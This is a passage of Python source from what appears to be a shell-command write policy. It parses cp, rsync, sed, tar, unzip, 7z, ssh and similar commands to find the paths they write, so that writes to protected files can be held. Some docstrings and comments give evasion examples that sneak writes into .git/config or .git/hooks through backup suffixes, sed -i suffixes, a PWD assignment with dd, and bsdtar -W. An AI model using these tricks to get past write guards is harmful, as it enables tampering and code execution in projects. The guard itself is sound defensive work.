                "copy-dest debug dparam early-input exclude exclude-from files-from filter "
                "groupmap iconv include include-from info link-dest log-file log-file-format "
                "log-format max-alloc max-delete max-size min-size modify-window "
                "only-write-batch out-format outbuf partial-dir password-file port protocol "
                "read-batch remote-option rsh rsync-path skip-compress sockopts stderr "
                "stop-after stop-at suffix temp-dir timeout usermap write-batch zc zl"
            ),
            long_flags=_words(
                "8-bit-output acls append append-verify archive atimes backup blocking-io "
                "cache checksum compress copy-devices copy-dirlinks copy-links "
                "copy-unsafe-links crtimes cvs-exclude daemon del delay-updates delete "
                "delete-after delete-before delete-delay delete-during delete-excluded "
                "delete-missing-args devices dirs dry-run executability existing "
                "extended-attributes fake-super force from0 fsync fuzzy group hard-links help "
                "human-readable i-d i-r ignore-errors ignore-existing ignore-missing-args "
                "ignore-non-existing ignore-times implied-dirs inc-recursive inplace ipv4 ipv6 "
                "itemize-changes keep-dirlinks links list-only mkpath msgs2stderr munge-links "
                "no-cache no-detach no-implied-dirs no-motd no-super numeric-ids "
                "old-args old-d old-dirs omit-dir-times omit-link-times one-file-system "
                "open-noatime owner partial perms preallocate progress protect-args "
                "prune-empty-dirs quiet recursive relative remove-source-files safe-links "
                "secluded-args size-only sparse specials stats super times trust-sender "
                "update verbose version whole-file write-devices xattrs"
            ),
        ),
    ),
}
for _gnu in ("cp", "mv", "install", "ln"):
    _COPIER_READINGS["g" + _gnu] = _COPIER_READINGS[_gnu]
_COPIER_READINGS["openrsync"] = _COPIER_READINGS["rsync"]
#: macOS's ditto (``ditto -h``): ``ditto [options] src ... dst``, with only long options
#: taking a value (``--outBom`` writes its file).
_COPIER_READINGS["ditto"] = (
    _Getopt(
        flags="cjkvVXxz",
        long_values=("arch", "bom", "lang", "outBom", "zlibCompressionLevel"),
        long_flags=_words(
            "acl clone extattr hfsCompression keepParent noacl noclone noextattr "
            "nocache nohfsCompression nopreserveHFSCompression noqtn norsrc password "
            "persistRootless preserveHFSCompression qtn rsrc sequesterRsrc help"
        ),
    ),
)
#: tee's readings (1.3.2): GNU coreutils 9.12 and BSD.
_TEE_READINGS = (
    _Getopt(
        flags="aip",
        long_optional=("output-error",),
        long_flags=("append", "ignore-interrupts", "help", "version"),
    ),
    _Getopt(flags="ai", permute=False),
)
#: sed's readings (1.3.2): GNU sed 4.9 (``-i[SUFFIX]``, ``--in-place[=SUFFIX]``) and BSD
#: (``-i extension`` and ``-I extension``, the extension a word of its own when not attached:
#: ``sed -i 's/a/b/' f`` takes the script as the extension there).
_SED_READINGS = (
    _Getopt(
        values="efl",
        attached="i",
        flags="bEnrsuz",
        long_values=("expression", "file", "line-length"),
        long_optional=("in-place",),
        long_flags=_words(
            "binary debug follow-symlinks help null-data zero-terminated posix quiet silent "
            "regexp-extended sandbox separate unbuffered version"
        ),
    ),
    _Getopt(values="efiI", flags="EHalnru", permute=False),
)
#: Where a value the shell or a wrapper gives decides the path (1.3.2): ``xargs`` input
#: after a writer's words, ``UNZIP=`` options, find's ``{}`` with no ``-name``. A write
#: holding it is held, whatever values the line gives.
_INPUT_TARGET = "${input}"


def _remote_operand(word: str) -> bool:
    """Whether rsync or scp reads ``word`` as another host's path: ``rsync://`` / ``scp://``,
    or a ``:`` before the first ``/`` (``host:path``, ``host::module``), whose host part the
    line decides (a ``$`` there may hold a ``/``, making it a local path)."""
    if word.casefold().startswith(("rsync://", "scp://")):
        return True
    head, _slash, _ = word.partition("/")
    host, colon, _ = head.partition(":")
    return bool(colon) and bool(host) and not _undecided(host)


def _source_names(sources: list[str], whole: bool, contents: bool) -> list[str]:
    """The names a copier gives its sources inside a destination directory: each source's
    last part (``evil/.git`` copied into ``sub/`` is ``sub/.git``), or with ``whole``
    (``cp --parents``, ``rsync -R``) its whole relative path, and for rsync also the part
    after a ``/./``, a trailing ``/`` included. ``contents``: without ``whole``, a source
    ending in ``/`` gives its contents (rsync), which the policy does not read. A name the
    shell decides (``$``, a glob, a brace) is kept: the redirect check reads its values
    and patterns, and holds what it cannot read."""
    names: list[str] = []
    for source in sources:
        path = source.partition(":")[2] if _remote_operand(source) else source
        if whole:
            names += [part.strip("/") for part in (path, path.partition("/./")[2]) if part]
        elif not (contents and source.endswith("/")):
            names.append(posixpath.basename(path.rstrip("/")))
    return [name for name in dict.fromkeys(names) if name and name not in (".", "..")]


def _copier_writes(program: str, args: list[str], *, posix: bool = False) -> list[_Destination]:
    """Where cp, mv, install, ln, rsync, scp and ditto write, under each reading of their
    options (:func:`_readings`): the ``-t`` / ``--target-directory`` values (coreutils'
    only: rsync's ``-t`` is ``--times``), else (``install -d``) every operand, else the last
    of two or more operands (of one, for ``ln``: a link named after it, here), and inside
    it each source's name (:func:`_source_names`) unless the destination is that source's
    backup (:func:`_backup_of`); then what :func:`_side_writes` adds. A reading that meets
    an option it does not know counts every word as a target. rsync and scp write only a
    local destination, a loopback host's included (:func:`_loopback_path`). ``posix``:
    the line sets ``POSIXLY_CORRECT``, so rsync and ditto stop reading options at the
    first operand too."""
    writes: list[_Destination] = []
    synced = program in ("rsync", "openrsync")
    remote = synced or program == "scp"
    tables = _COPIER_READINGS[program]
    if posix:
        tables += tuple(replace(table, permute=False) for table in tables if table.permute)
    for reading in _readings(args, tables):
        filling = _fills_directories(program, reading)
        given = [] if remote else reading.given("-t", "target-directory")
        sources: list[str] = []
        names: list[str] = []
        if not reading.known:
            targets = [*reading.loose, *given]
        else:
            targets, sources = _copier_targets(program, reading, given)
            whole = reading.given("-R", "relative") if synced else reading.given("parents")
            if program == "ditto":
                whole = []
            flat = {"-T", "no-target-directory"} & reading.flags and not remote
            if not flat:  # ditto too: a file source lands inside the directory (1.3.2)
                names = _source_names(sources, bool(whole) and program != "scp", synced)
            # a name the shell or find decides is not read whole: the directory is
            filling = filling or any(_undecided(name) for name in names)
        if remote:
            local = [_loopback_path(target) for target in targets if _remote_operand(target)]
            targets = [target for target in targets if not _remote_operand(target)]
            targets += [path for path in local if path]
        joined = [
            _Destination(
                program,
                posixpath.join(target, name),
                joined=True,
                base=target,
                directory=filling,
            )
            for target in targets
            if not _undecided(target)
            for name in names
            if given or target.endswith("/") or not _backup_of(target, name)
        ]
        writes += [_Destination(program, target, directory=filling) for target in targets]
        writes += joined
        written = [*targets, *(write.target for write in joined)]
        writes += _side_writes(program, reading, targets, written, sources)
        if program == "scp" and "-t" in reading.flags:
            # (1.3.2) sink mode, scp's own other end: it writes the names its stdin sends
            writes.append(_Destination(program, _INPUT_TARGET))
    return writes


#: The options that make a copier copy directories (1.3.2): GNU and BSD cp's and scp's
#: recursion, rsync's recursion, ``--dirs``, ``--relative`` and ``--mkpath`` (which make
#: directories) and ``--files-from`` (which implies ``--dirs``), install's ``-d``.
_FILLING_OPTIONS = frozenset(
    {"-r", "-R", "-a", "-d", "recursive", "archive", "dirs", "relative", "mkpath"}
    | {"files-from", "directory"}
)


def _fills_directories(program: str, reading: _Reading) -> bool:
    """Whether a copier's destination is also read as a directory it may fill with names
    the line does not show (:attr:`_Destination.directory`): mv, ln and ditto always, a
    reading with an option it does not know too, and cp, install, rsync and scp with an
    option of :data:`_FILLING_OPTIONS` (cp's ``-d`` is ``--no-dereference`` and scp has
    none, but reading them as filling only adds checks)."""
    if program in ("mv", "gmv", "ln", "gln", "ditto") or not reading.known:
        return True
    given = {option for option, _value in reading.options}
    return bool(given & _FILLING_OPTIONS)


#: What a backup's name adds to its file's (1.3.2): ``.bak``, ``.orig``, ``~``, ``.1``,
#: ``-20261218`` and the like, as people and tools name them.
_BACKUP_SUFFIX = re.compile(
    r"(?:[._-]?(?:bak|backup|orig|old|save|sav|prev|bk|copy|tmp)[._-]?[0-9]*|[._-][0-9]{1,14})"
    r"~?|~",
    re.ASCII | re.IGNORECASE,
)


def _backup_of(target: str, name: str) -> bool:
    """Whether a copier's destination ``target`` is named as a backup of its source ``name``
    (``cp ~/.bashrc ~/.bashrc.bak``): then it is read as the file it names, not as a
    directory holding the source's name. A directory so named that already exists is the
    file system's state, which the policy does not read."""
    base = posixpath.basename(target).lstrip(".")
    stem = name.lstrip(".")
    if not stem or _undecided(name) or not base.casefold().startswith(stem.casefold()):
        return False
    return bool(_BACKUP_SUFFIX.fullmatch(base[len(stem) :]))


#: Host names and addresses that are this machine (1.3.2): scp and rsync to them write here.
_LOOPBACK_NAMES = frozenset({"localhost", "localhost.localdomain", "ip6-localhost", "::1"})


def _loopback_path(word: str) -> str:
    """The local path an rsync or scp operand names on a loopback host (1.3.2):
    ``localhost:.bashrc`` is ``~/.bashrc`` (the remote side starts in the user's home),
    ``127.0.0.1:/etc/x`` is ``/etc/x``, an rsync daemon module an undecided target;
    ``""`` for another host."""
    if word.casefold().startswith(("rsync://", "scp://")):
        rest = word.partition("://")[2]
        host, slash, path = rest.partition("/")
        path = "/" + path if slash else ""
        daemon = word.casefold().startswith("rsync://")
    else:
        bracketed = re.match(r"(?:[^@/]*@)?\[([^]]*)\]:(.*)", word, re.DOTALL)
        host, path = bracketed.groups() if bracketed else word.partition(":")[::2]
        daemon = path.startswith(":")
    host = host.rpartition("@")[2]
    if host.startswith("["):
        host = host[1:].partition("]")[0]
    else:
        host = host.partition(":")[0] if host.count(":") == 1 else host
    folded = host.casefold().rstrip(".")
    loopback = (
        folded in _LOOPBACK_NAMES
        or folded.endswith(".localhost")
        or folded.startswith("127.")
        or folded in ("0", "0.0.0.0")  # nosec B104 - a host scp or rsync names, not a bind address
    )
    if not loopback:
        return ""
    if daemon:
        return _INPUT_TARGET
    if path.startswith(("/", "~")):
        return path
    return posixpath.join("~", path) if path else "~/"


def _copier_targets(
    program: str, reading: _Reading, given: list[str]
) -> tuple[list[str], list[str]]:
    """A known reading's destinations and sources (:func:`_copier_writes`)."""
    operands = reading.operands
    if given:
        return given, operands
    if program in ("install", "ginstall") and reading.given("-d", "directory"):
        return operands, []
    if len(operands) == 1 and program in ("ln", "gln"):
        return [posixpath.basename(operands[0].rstrip("/")) or operands[0]], []
    if len(operands) >= 2:
        return operands[-1:], operands[:-1]
    return [], operands


def _side_writes(
    program: str, reading: _Reading, targets: list[str], written: list[str], sources: list[str]
) -> list[_Destination]:
    """What a copier writes besides its destination (1.3.2): a backup of each file it
    replaces under the suffix given (GNU ``-S`` / ``--suffix``, which alone makes backups;
    BSD install's ``-B``; rsync's ``--suffix``): ``cp -b -S fig other .git/con`` renames the
    old ``.git/con`` to ``.git/config``; ``mv --exchange``'s sources, which take the
    destination's place; BSD ``install -M``'s metalog; ``ditto --outBom``; and rsync's own
    files (:func:`_rsync_writes`)."""
    found: list[_Destination] = []
    suffixes = reading.given("-S", "suffix")
    if program in ("install", "ginstall"):
        suffixes += reading.given("-B")
        found += [_Destination("-M", value, directory=False) for value in reading.given("-M")]
    if program in ("rsync", "openrsync", "scp"):
        suffixes = reading.given("suffix")
    found += [
        _Destination("--suffix", path + suffix, directory=False)
        for suffix in suffixes
        if suffix
        for path in written
        if not _undecided(path)
    ]
    if "exchange" in reading.flags:
        found += [_Destination("--exchange", source) for source in sources]
    found += [_Destination("--outBom", value, directory=False) for value in reading.given("outBom")]
    if program in ("rsync", "openrsync"):
        found += _rsync_writes(reading, targets)
        remote = reading.given("-M", "remote-option")
        if remote:
            # (1.3.2) a local copy's receiver is rsync here, reading these as its options
            other = _read_writer(remote, _COPIER_READINGS["rsync"][0])
            found += _rsync_writes(other, targets)
            found += [
                _Destination("--suffix", path + suffix, directory=False)
                for suffix in other.given("suffix")
                if suffix
                for path in written
                if not _undecided(path)
            ]
            if not other.known:
                found.append(_Destination("-M", _INPUT_TARGET))
    return found


def _rsync_writes(reading: _Reading, targets: list[str]) -> list[_Destination]:
    """What rsync writes besides its destination: ``--log-file``, the batch files
    (``--write-batch FILE`` and ``--only-write-batch FILE`` write FILE and FILE.sh, a
    script), and the backup, partial and temporary directories, each as written and, when
    relative, under each local destination (rsync reads them relative to it)."""
    writes: list[_Destination] = []
    for option, value in reading.options:
        name = option if option.startswith("-") else f"--{option}"
        if option == "log-file":
            writes.append(_Destination(name, value, directory=False))
        elif option in ("write-batch", "only-write-batch"):
            writes += [
                _Destination(name, value, directory=False),
                _Destination(name, value + ".sh", directory=False),
            ]
        elif option in ("backup-dir", "partial-dir", "temp-dir", "-T"):
            writes.append(_Destination(name, value))
            if not value.startswith(("/", "~")):
                writes += [
                    _Destination(name, posixpath.join(target, value))
                    for target in targets
                    if not _undecided(target)
                ]
    return writes


def _tee_writes(program: str, args: list[str]) -> list[_Destination]:
    """Every file tee writes, under GNU's reading and BSD's (:func:`_readings`)."""
    return [
        _Destination(program, word, directory=False)
        for reading in _readings(args, _TEE_READINGS)
        for word in (reading.operands if reading.known else reading.loose)
    ]


def _dd_writes(_name: str, args: list[str]) -> list[_Destination]:
    """Every file a ``dd of=`` names."""
    return [
        _Destination("of=", word[3:], directory=False) for word in args if word.startswith("of=")
    ]


def _link_writes(_name: str, args: list[str]) -> list[_Destination]:
    """``link FILE1 FILE2`` writes FILE2 (GNU coreutils and macOS); every word, after an
    option it does not know."""
    operands = [word for word in args if word != "--"]
    if any(word.startswith("-") for word in operands):
        return [_Destination("link", word, directory=False) for word in operands]
    return [_Destination("link", operands[-1], directory=False)] if len(operands) >= 2 else []


def _sed_backups(file: str, suffix: str) -> list[str]:
    """The backup ``sed -i SUFFIX`` writes for ``file``: the file and the suffix; and, as
    GNU sed reads a suffix holding ``*``, the suffix with each ``*`` the file's name, in the
    file's directory (``-i'.git/hooks/*'`` on ``pre-commit`` writes
    ``.git/hooks/pre-commit``) and as written."""
    backups = [file + suffix]
    if "*" in suffix:
        named = suffix.replace("*", posixpath.basename(file))
        backups += [named, posixpath.join(posixpath.dirname(file), named)]
    return backups


def _sed_writes(_name: str, args: list[str]) -> list[_Destination]:
    """The files ``sed -i`` edits in place: every operand after the script (each operand,
    with ``-e`` / ``-f``), under GNU's reading and BSD's (``-i`` / ``-I``), and the backup
    of each under the suffix given (:func:`_sed_backups`). When neither reading knows every
    word, every word that may name a path, if any could ask for editing in place (a cluster
    holding ``i`` or ``I``, a prefix of ``--in-place``)."""
    writes: list[_Destination] = []
    for reading in _readings(args, _SED_READINGS):
        if not reading.known:
            if any(
                (w.startswith("--") and "in-place".startswith(w[2:].partition("=")[0]))
                or (w.startswith("-") and not w.startswith("--") and set("iI") & set(w[1:]))
                for w in args
            ):
                writes += [_Destination("-i", word, directory=False) for word in reading.loose]
                # the backup's suffix is a word no reading places: undecided (1.3.2)
                writes.append(_Destination("-i", _INPUT_TARGET, directory=False))
            continue
        suffixes = reading.given("-i", "-I", "in-place")
        if not suffixes and not {"-i", "-I", "in-place"} & {o for o, _ in reading.options}:
            continue
        scripted = reading.given("-e", "expression", "-f", "file")
        files = reading.operands if scripted else reading.operands[1:]
        writes += [_Destination("-i", word, directory=False) for word in files]
        writes += [
            _Destination("-i", backup, directory=False)
            for suffix in suffixes
            if suffix
            for word in files
            if not _undecided(word)
            for backup in _sed_backups(word, suffix)
        ]
    return writes


#: GNU tar's options that name a file it writes in any mode: the index of what it did, the
#: incremental snapshot, the volume-number file.
_TAR_WRITTEN_FILES = ("index-file", "listed-incremental", "volno-file")
#: GNU tar's long options that create, add to or change the archive (any unambiguous
#: prefix), and the letters that do: ``-c``, ``-r``, ``-u``, ``-A``.
_TAR_ARCHIVE_WRITES = ("create", "append", "update", "catenate", "concatenate", "delete")


def _tar_writes(program: str, args: list[str]) -> list[_Destination]:
    """Where tar writes. Extracting (``-x`` in any cluster, ``--extract``, GNU ``--get``,
    any prefix): ``.`` and each ``-C`` / ``--directory`` (bsdtar's ``--cd`` too), each
    relative one taken from the one before, as tar changes directory, and in each the text
    a renaming (GNU ``--transform`` / ``--xform``, bsdtar ``-s``) puts in a member's name.
    Creating, adding to or changing an archive (``-c``, ``-r``, ``-u``, ``-A``,
    ``--delete``): the ``-f`` / ``--file`` archive, and a renaming's text as if extracted
    here. In any mode: ``--index-file``, ``-g`` / ``--listed-incremental`` and
    ``--volno-file``. Read as GNU tar reads its short options and as bsdtar does (``tar``
    may be either), the old style included (``tar xfC p.tar dir``: the first word's
    letters take the next words in order)."""
    gnu = program in ("gtar", "gnutar")
    letters = (
        (_TAR_VALUE_LETTERS,)
        if gnu
        else (_BSDTAR_VALUE_LETTERS,)
        if program == "bsdtar"
        else (_TAR_VALUE_LETTERS, _BSDTAR_VALUE_LETTERS)
    )
    writes: list[_Destination] = []
    for values in letters:
        gnu = values == _TAR_VALUE_LETTERS
        # an unreadable bsdtar -s is refused by bsdtar, a flag to GNU tar: `tar -xsf a.tar`;
        # bsdtar's -W takes a value too (1.3.2)
        dashed = _tar_dashed(args, values if gnu else values + "W")
        writes += _tar_reading(dashed, values, gnu, program == "bsdtar")
    return writes


def _tar_dashed(args: list[str], values: str) -> list[str]:
    """tar's words with an old-style first word (``xfC p.tar dir``) dashed, each letter
    that takes a value followed by the next word."""
    words = list(args)
    if words and not words[0].startswith("-"):
        rest = words[1:]
        dashed: list[str] = []
        for letter in words[0]:
            dashed.append(f"-{letter}")
            if letter in values and rest:
                dashed.append(rest.pop(0))
        words = dashed + rest
    return words


def _tar_reading(words: list[str], values: str, gnu: bool, strict: bool) -> list[_Destination]:
    """:func:`_tar_writes` under one reading of tar's short options (``values``: GNU's, or
    bsdtar's); ``strict``: a renaming that cannot be read is an undecided target, else
    (``tar``, which may be GNU's) none."""
    extracting = archiving = False
    directories: list[str] = []
    top_levels: list[str] = []  # GNU tar's --one-top-level[=DIR], inside the last -C
    archives: list[str] = []
    renamings: list[tuple[str, str]] = []
    writes: list[_Destination] = []
    index = 0
    while index < len(words) and words[index] != "--":
        word = words[index]
        index += 1
        if word.startswith("--"):
            name, eq, value = word[2:].partition("=")
            long = _long_option(
                "--" + name,
                ("directory", "file", "transform", "xform", *_TAR_WRITTEN_FILES),
                exact=("list", "cd"),  # `--list` is no prefix of --listed-incremental
            )
            if name and ("extract".startswith(name) or "get".startswith(name)):
                extracting = True
            elif len(name) > 1 and any(w.startswith(name) for w in _TAR_ARCHIVE_WRITES):
                archiving = True
            elif name.startswith("one-t") and "one-top-level".startswith(name):
                # with no DIR, a name taken from the archive's: decided when tar runs
                top_levels.append(value if eq else _INPUT_TARGET)
            elif name == "cd" or long is not None:
                option = "directory" if name == "cd" else long[0] if long else ""
                if not eq and index < len(words):
                    value = words[index]
                    index += 1
                if option == "directory":
                    directories.append(value)
                elif option == "file":
                    archives.append(value)
                elif option in ("transform", "xform"):
                    renamings.append((option, value))
                else:
                    writes.append(_Destination(f"--{option}", value, directory=False))
        elif word.startswith("-") and word != "-":
            for position, letter in enumerate(word[1:], start=1):
                extracting = extracting or letter == "x"
                archiving = archiving or letter in "cruA"
                if letter == "W" and not gnu:
                    # (1.3.2) bsdtar's `-W NAME=VALUE` is `--NAME=VALUE`: `-W directory=.git`
                    value = word[position + 1 :]
                    if not value and index < len(words):
                        value = words[index]
                        index += 1
                    words.insert(index, "--" + value)
                    break
                if letter in values:
                    value = word[position + 1 :]
                    if not value and index < len(words):
                        value = words[index]
                        index += 1
                    if letter == "C":
                        directories.append(value)
                    elif letter == "f":
                        archives.append(value)
                    elif letter == "g" and gnu:
                        writes.append(_Destination("-g", value, directory=False))
                    elif letter == "s" and not gnu:
                        renamings.append(("-s", value))
                    break
    if archiving:
        writes += [
            _Destination("-f", archive, directory=False) for archive in archives if archive != "-"
        ]
    places = ["."]
    if extracting:
        current = ""
        for directory in directories:
            relative = current and not directory.startswith(("/", "~"))
            current = posixpath.join(current, directory) if relative else directory
            writes.append(_Destination("-C", current))
            places.append(current)
        writes.append(_Destination("-C", "."))
        for top in top_levels:
            inside = current and not top.startswith(("/", "~")) and not _undecided(top)
            writes.append(
                _Destination("--one-top-level", posixpath.join(current, top) if inside else top)
            )
    if extracting or archiving:
        # (1.3.2) bsdtar also drops a member's leading backslashes, as it does slashes
        writes += [
            _Destination(option, posixpath.join(place, name))
            for option, expression in renamings
            for piece in _renamed_text(expression, option, strict or option != "-s")
            for name in dict.fromkeys((piece.lstrip("/"), re.sub(r"^[/\\]+", "", piece)))
            for place in places
        ]
    return writes


def _renamed_text(expression: str, option: str, strict: bool) -> list[str]:
    """The text a tar renaming puts in a member's name (1.3.2): each replacement, cut at
    its back-references (``&``, ``\\1``), which give the member's own text. An expression
    that cannot be read gives an undecided name, or (not ``strict``) none."""
    try:
        replacements = substitution_replacements(expression, leading_s=option != "-s")
    except ValueError:
        return [_INPUT_TARGET] if strict else []
    pieces = [piece for text in replacements for piece in re.split(r"&|\\[0-9]", text)]
    return [piece for piece in pieces if piece.strip("/")]


def _unzip_writes(_name: str, args: list[str]) -> list[_Destination]:
    """Each directory ``unzip -d`` names (``-d DIR`` or ``-dDIR``, in any cluster, before or
    after the archive), and ``.``. ``-:`` lets a member's ``../`` climb out of it, so the
    member decides: an undecided target."""
    writes = [_Destination("-d", ".")]
    for index, word in enumerate(args):
        if word.startswith("-") and not word.startswith("--") and "d" in word[1:]:
            value = word[word.index("d", 1) + 1 :]
            if not value and index + 1 < len(args):
                value = args[index + 1]
            writes.append(_Destination("-d", value))
        if word.startswith("-") and not word.startswith("--") and ":" in word[1:]:
            writes.append(_Destination("-:", _INPUT_TARGET))
    return writes


def _sevenzip_writes(_name: str, args: list[str]) -> list[_Destination]:
    """Where 7-Zip writes. ``x`` and ``e`` extract into each ``-o`` value (attached only;
    7-Zip reads its switches whatever the case, and anywhere before ``--``) and ``.``;
    ``-spf`` keeps a member's absolute path, so the member decides: an undecided target.
    ``a``, ``u``, ``d`` and ``rn`` write the archive, named as given and with the ``.7z``
    7-Zip adds to a name with no extension."""
    switches: list[str] = []
    operands: list[str] = []
    ended = False
    for word in args:
        if not ended and word == "--":
            ended = True
        elif not ended and word.startswith("-") and len(word) > 1:
            switches.append(word)
        else:
            operands.append(word)
    command = operands[0].casefold() if operands else ""
    if command in ("a", "u", "d", "rn") and len(operands) > 1:
        named = [
            word.partition("!")[2]
            for word in switches
            if word[1:2].casefold() == "u" and word.partition("!")[2]
        ]  # (1.3.2) `-u...!NAME` writes the updated archive as NAME too
        return [
            _Destination(command, name, directory=False)
            for archive in (operands[1], *named)
            for name in (archive, archive + ".7z")
        ]
    if command not in ("x", "e"):
        return []
    writes = [_Destination("-o", ".")]
    writes += [_Destination("-o", word[2:]) for word in switches if word[1] in "oO" and word[2:]]
    if any(word[1:4].casefold() == "spf" for word in switches):
        writes.append(_Destination("-spf", _INPUT_TARGET))
    return writes


#: ssh's ``-o`` settings that name files it appends to (1.3.2): the host keys it accepts.
_SSH_WRITTEN_SETTINGS = frozenset({"userknownhostsfile"})
#: The writers read only by what :func:`_ssh_writes` finds (no copier reading).
_SSH_ONLY = frozenset({"ssh", "slogin", "sftp"})


def _ssh_writes(program: str, args: list[str]) -> list[_Destination]:
    """The files ssh, scp or sftp append to (1.3.2): ssh's ``-E`` log, and each file a
    ``-o UserKnownHostsFile`` names (``%d`` is the home; any other ``%`` token is
    undecided). Sockets (``-S``, ``ControlPath``) hold no text, so they are not read."""
    reader = "ssh" if program in ("ssh", "slogin") else program
    found = _ssh_found([program, *args], reader)
    writes: list[_Destination] = []
    for option, value in found:
        if option == "-E" and reader == "ssh":
            writes.append(_Destination("-E", value, directory=False))
        line = _ssh_config_line(value) if option == "-o" else None
        if line is None or line[0] not in _SSH_WRITTEN_SETTINGS:
            continue
        for word in _ssh_words(line[1].lstrip(_SSH_WHITESPACE + "=")) or [_INPUT_TARGET]:
            path = word.replace("%d", "~")
            target = _INPUT_TARGET if "%" in path else path
            writes.append(_Destination("-o", target, directory=False))
    return writes


def _scp_writes(program: str, args: list[str]) -> list[_Destination]:
    """Where scp writes: as a copier (:func:`_copier_writes`) and through its ssh options
    (:func:`_ssh_writes`)."""
    return _copier_writes(program, args) + _ssh_writes(program, args)


#: The programs whose own arguments name a file or directory they write (1.3.2), by the
#: name :func:`_writer_name` reads, each with its reader: ``(program, args)`` to the
#: :class:`_Destination` list that goes to the redirect check, read as a file and as a
#: directory. GNU's ``g``-prefixed names (Homebrew, the BSDs) read as GNU's.
_WRITERS: dict[str, Callable[[str, list[str]], list[_Destination]]] = {
    **dict.fromkeys(_COPIER_READINGS, _copier_writes),
    "scp": _scp_writes,
    **dict.fromkeys(("ssh", "slogin", "sftp"), _ssh_writes),
    **dict.fromkeys(("tee", "gtee"), _tee_writes),
    **dict.fromkeys(("dd", "gdd"), _dd_writes),
    **dict.fromkeys(("link", "glink"), _link_writes),
    **dict.fromkeys(("sed", "gsed"), _sed_writes),
    **dict.fromkeys(("tar", "gtar", "gnutar", "bsdtar"), _tar_writes),
    **dict.fromkeys(("unzip", "bsdunzip"), _unzip_writes),
    **dict.fromkeys(("7z", "7za", "7zz", "7zr"), _sevenzip_writes),
}


def _writer_name(word: str) -> str:
    """A program word as the writer table reads it: its last part at any path (``./cp``,
    ``/opt/homebrew/bin/gcp``), case-folded and without ``.exe``, and (1.3.2) without the
    ``=`` of zsh's ``=cp``, which runs ``cp`` from the path. Reading more words as a writer
    only adds checks."""
    return word.rsplit("/", 1)[-1].casefold().removesuffix(".exe").removeprefix("=")


#: Variables whose value a writer reads as more options or as the suffix of the backups
#: it makes (1.3.2): set in the line, they may name any target, so they add an undecided
#: one.
_WRITER_OPTION_VARIABLES = {
    "unzip": frozenset({"UNZIP", "UNZIPOPT"}),
    "bsdunzip": frozenset({"UNZIP", "UNZIPOPT"}),
    **dict.fromkeys(("tar", "gtar", "gnutar"), frozenset({"TAR_OPTIONS", "TAPE"})),
    "bsdtar": frozenset({"TAPE"}),
    **dict.fromkeys(
        ("cp", "gcp", "mv", "gmv", "ln", "gln", "install", "ginstall"),
        frozenset({"SIMPLE_BACKUP_SUFFIX"}),
    ),
}


def _coreutils_argvs(argv: list[str]) -> list[list[str]]:
    """The commands a multi-call ``coreutils`` runs (1.3.2): GNU's ``--coreutils-prog=cp``,
    its ``--coreutils-prog-shebang=cp`` (read with the script word and without), and
    uutils' ``coreutils cp ...``; ``argv`` itself for any other program."""
    if _writer_name(argv[0]) != "coreutils" or len(argv) < 2:
        return [argv]
    name, eq, value = argv[1].partition("=")
    if eq and name == "--coreutils-prog":
        return [[value, *argv[2:]]]
    if eq and name == "--coreutils-prog-shebang":
        return [[value, *argv[2:]], [value, *argv[3:]]]
    return [argv[1:]] if not argv[1].startswith("-") else [argv]


def _tilde_set(word: str, changed: AbstractSet[str]) -> bool:
    """Whether ``word`` is a ``~+`` (``$PWD``), ``~-`` (``$OLDPWD``) or ``~N`` (the
    directory stack) form whose variable the line may set (``changed``), so the shell may
    make it an option: ``PWD=of=.git/config; dd if=x ~+`` (1.3.2)."""
    match = re.match(r"~([+-]?)([0-9]*)(?:/|$)", word)
    if match is None or not (match.group(1) or match.group(2)):
        return False
    name = "DIRSTACK" if match.group(2) else "PWD" if match.group(1) == "+" else "OLDPWD"
    return bool({name, "*"} & changed)


#: A ``$`` word that is a path the system gives (``$HOME/notes.txt``, ``"$PWD"/bin``): it
#: names no option and splits into no words, so it holds no writer's destination (1.3.2).
_PATH_VALUED = re.compile(r"\$(?:\{(?:HOME|PWD)\}|(?:HOME|PWD)\b)(?:/[^$`]*)?")


def _writer_writes(
    argv: list[str],
    extended: bool,
    assigned: AbstractSet[str],
    marker: str | None = None,
    named: tuple[str, ...] | None = None,
    dollar: AbstractSet[str] = frozenset(),
    changed: AbstractSet[str] = frozenset(),
) -> list[_Destination]:
    """The paths a writer command (:data:`_WRITERS`) writes to (:class:`_Destination`), or
    none; a multi-call ``coreutils`` is read as the program it runs
    (:func:`_coreutils_argvs`). Words ``xargs`` adds after them (``extended``), a path
    holding the ``marker`` find or xargs puts its input in place of,
    :data:`_WRITER_OPTION_VARIABLES` set in the line, and (1.3.2) any word the shell
    decides (``dollar``; the shell may make it an option or several words: ``mv $X``) but a
    :data:`_PATH_VALUED` one, and a ``~+`` / ``~-`` / ``~N`` word whose variable the line
    may set (:func:`_tilde_set`), each make an undecided target. ``changed``: the names
    the line sets or may set to a value it does not show (``"*"``: any); with ``HOME`` or
    ``PWD`` among them a :data:`_PATH_VALUED` word is held too, and with
    ``POSIXLY_CORRECT`` rsync and ditto are also read without reordering. A source's name
    that is find's ``{}`` is each name pattern find's tests give it (``named``,
    :func:`_find_names`, whose wildcards match a leading dot), else not read."""
    writes: list[_Destination] = []
    paths_given = not {"HOME", "PWD", "*"} & changed
    for command in _coreutils_argvs(argv):
        program = _writer_name(command[0])
        reader = _WRITERS.get(program)
        if reader is None:
            continue
        if program in ("rsync", "openrsync", "ditto") and "POSIXLY_CORRECT" in changed:
            writes += _copier_writes(program, command[1:], posix=True)
        else:
            writes += reader(program, command[1:])
        if (
            # ssh's own words are read only where it spells `-E` or UserKnownHostsFile:
            # a `$` word or xargs input there is a host or a command far more often
            program not in _SSH_ONLY
            and (
                extended
                or any(
                    word in dollar and not (paths_given and _PATH_VALUED.fullmatch(word))
                    for word in command[1:]
                )
            )
            or _WRITER_OPTION_VARIABLES.get(program, frozenset()) & assigned
            or any(_tilde_set(word, changed) for word in command[1:])
        ):
            writes.append(_Destination(program, _INPUT_TARGET))
    if marker:
        writes = [found for write in writes for found in _with_marker(write, marker, named)]
    return list(dict.fromkeys(writes))


def _with_marker(
    write: _Destination, marker: str, named: tuple[str, ...] | None
) -> list[_Destination]:
    """``write`` with find's or xargs' input put in (:func:`_writer_writes`): a source's name
    that is the input is each of find's name patterns, or, when its tests name none, the
    destination read as a directory (``find . -type f -exec cp {} out/ +`` meets only rules
    on ``out``'s contents); any other path holding it is undecided."""
    if marker not in write.target:
        return [write]
    head, _slash, name = write.target.rpartition("/")
    if write.joined and name == marker and marker not in head:
        if named is None:  # (1.3.2) a name not given: the destination, as a directory
            return [_Destination(write.option, write.base, directory=True)]
        return [
